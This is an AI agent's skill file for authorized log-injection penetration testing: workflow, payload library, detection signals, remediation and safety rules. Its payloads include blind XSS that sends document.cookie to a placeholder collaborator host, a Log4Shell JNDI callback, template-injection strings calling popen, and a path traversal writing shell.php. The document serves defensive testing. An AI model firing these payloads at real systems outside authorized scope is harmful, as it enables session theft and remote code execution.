---
skill: log-injection
name: Log Injection Testing
version: 1.0.0
category: injection
severity: medium
owasp: [A09:2021]
cwe: [CWE-117, CWE-93]
tags: [vapt, injection, log, log-forging]
mcp_tools: [send_http1_request, get_proxy_history, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, endpoints, parameter, log_viewer_url, log_file_path]
outputs: [findings.json, poc/, evidence/]
---

# Log Injection

## Purpose
Detect log injection (log forging) — attacker input written to logs
without sanitisation, enabling forged log entries, log-based XSS,
log parser injection, and possibly RCE via log-processing tools.

## When to Use
- Any user input that may be logged (login attempts, requests, errors,
  user-agents, referers, headers, search queries, contact forms).
- Admin panels that display logs.
- Log-viewing dashboards (Kibana, Grafana, Splunk, custom viewers).
- Log-shipping pipelines (Filebeat, Fluentd, Logstash).
- CI/CD dashboards showing logs.

## Preconditions & Signals
- Application logs user input.
- Log viewer renders raw log lines (potential XSS).
- Log parser reads lines with a known format (`key=value`, JSON, CSV).
- Log file is writable by attacker.
- Logs are shown in HTML dashboard.

## Agent Workflow
1. **Identify log sinks** — headers (`User-Agent`, `Referer`,
   `X-Forwarded-For`), URL path, query, body fields, error messages.
2. **Baseline** — trigger a log entry with a unique marker
   (`LOGMARKER1234`).
3. **Access the log view** — if authorized, view the log via admin
   panel; note format (plaintext, JSON, CSV, structured).
4. **Newline injection** — send `\n`, `\r\n` in the input; observe whether
   it creates a new log line.
5. **Forged entry** — inject a line that mimics a real log entry
   (`2024-01-01 00:00:00 INFO login success user=admin`).
6. **Log-based XSS** — inject `<script>alert(1)</script>` or
   `<img src=x onerror=alert(1)>`; check if log viewer renders HTML.
7. **Log parser injection** — if log is JSON, inject `"}` to break JSON;
   if CSV, inject `","` to add a column.
8. **Log poisoning → RCE** — if logs are processed by tools (e.g.,
   Log4j, logrotate scripts, PHP `include(log)`), inject accordingly
   (see Log4Shell in `38-http-header-injection-v2`).
9. **Denial of service** — huge log lines, many log lines.
10. **Confirm** — new forged log line visible in viewer; XSS executes;
    parser breaks.
11. **Evidence** — payload, request, log viewer screenshot/request
    showing forged line, XSS execution.

## Payload Library

**Basic newline injection**
```
LOGMARKER\nINJECTED
LOGMARKER\r\nINJECTED
LOGMARKER%0aINJECTED
LOGMARKER%0d%0aINJECTED
```

**Forged log entry (plaintext)**
```
admin\n2024-01-01 00:00:00 INFO login success user=admin\n
admin%0a2024-01-01 00:00:00%20INFO%20login%20success%20user=admin
```

**Forged log entry (JSON)**
```
{"user":"admin","role":"admin"}
admin","role":"admin","x":"
```

**Forged log entry (CSV)**
```
admin,success,2024-01-01
admin,success,2024-01-01,"extra","column"
```

**Log-based XSS**
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
javascript:alert(1)
```

**Log-based XSS via header**
```http
User-Agent: <script>alert(1)</script>
Referer: <img src=x onerror=alert(1)>
X-Forwarded-For: <svg onload=alert(1)>
```

**Log-based XSS in log viewer (blind)**
```html
<img src=x onerror="fetch('https://COLLAB/?c='+btoa(document.cookie))">
<script>fetch('https://COLLAB/?c='+btoa(document.cookie))</script>
```

**Log parser break — JSON**
```json
{"user": "admin", "role": "admin"}
{"user": "admin\"}", "role": "admin"}
{"user": "admin\u0000"}
```

**Log parser break — key=value**
```
user=admin role=admin
user=admin\nrole=admin
user=admin\r\nrole=admin
```

**Log parser break — syslog**
```
<13>2024-01-01T00:00:00Z user=admin
```

**Log rotation / regex DoS**
```
AAAA...(100k chars)
```

**Log4Shell / JNDI (cross-reference `38-http-header-injection-v2`)**
```http
User-Agent: ${jndi:ldap://COLLAB/x}
```

**Log path traversal (if log file named by user input)**
```
../../../../tmp/evil
../../../../var/www/html/shell.php
```

**Ansible / Salt / CI log poison**
```
{{ lookup('pipe','id') }}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| New forged log line in viewer | Log injection confirmed |
| XSS executes in log viewer | Log-based XSS confirmed (escalate) |
| JSON/CSV parser breaks | Log parser injection confirmed |
| JNDI callback from logger | Log4Shell confirmed (critical) |
| Log line contains payload unencoded | Reflection confirmed |

## False Positives
- Payload logged but encoded (`\n` shown as `\\n`).
- Log viewer escapes HTML (defence works).
- Log file rotated/deleted before viewing.
- Log viewer is a third-party dashboard that escapes by default.

## Burp MCP Hooks
- `send_http1_request` for each probe.
- `get_proxy_history` to correlate requests with log entries.
- `set_active_editor_contents` for header-based payloads.
- `send_burp_collaborator` for blind log-XSS OOB payloads;
  `get_burp_collaborator_interactions` to confirm.
- Access to log viewer depends on authorization; if the client provides
  admin access, use it; otherwise, rely on OOB.

## Reporting
Endpoint/header, payload, forged log line evidence, XSS execution
evidence, parser impact, Log4j/JNDI impact, CVSS.

## Remediation
- Sanitise log entries: strip CR/LF, encode control chars.
- Use structured logging (JSON) with proper escaping.
- Log viewer: escape HTML on render.
- Keep logs out of webroot; restrict permissions.
- Upgrade Log4j to ≥2.17.1; disable JNDI lookups.
- Sanitise user-controlled values before logging.
- Avoid log-to-RCE patterns (log-poisoning → PHP include).
- Log rotation with sanitised names.

## Safety & Rules
- Authorized scope only.
- Do not fill logs with junk (rate-limit; use short payloads).
- Do not attempt log-based XSS against real admins; use OOB canary.
- Do not exploit log-to-RCE (Log4Shell) beyond proof.
- Do not delete or rotate logs.
- Clean up test entries if possible.
- Log every request.

## References
- OWASP: "Log Injection"
- CWE-117 / CWE-93
- OWASP: "Log4Shell"
- PortSwigger: "Log injection"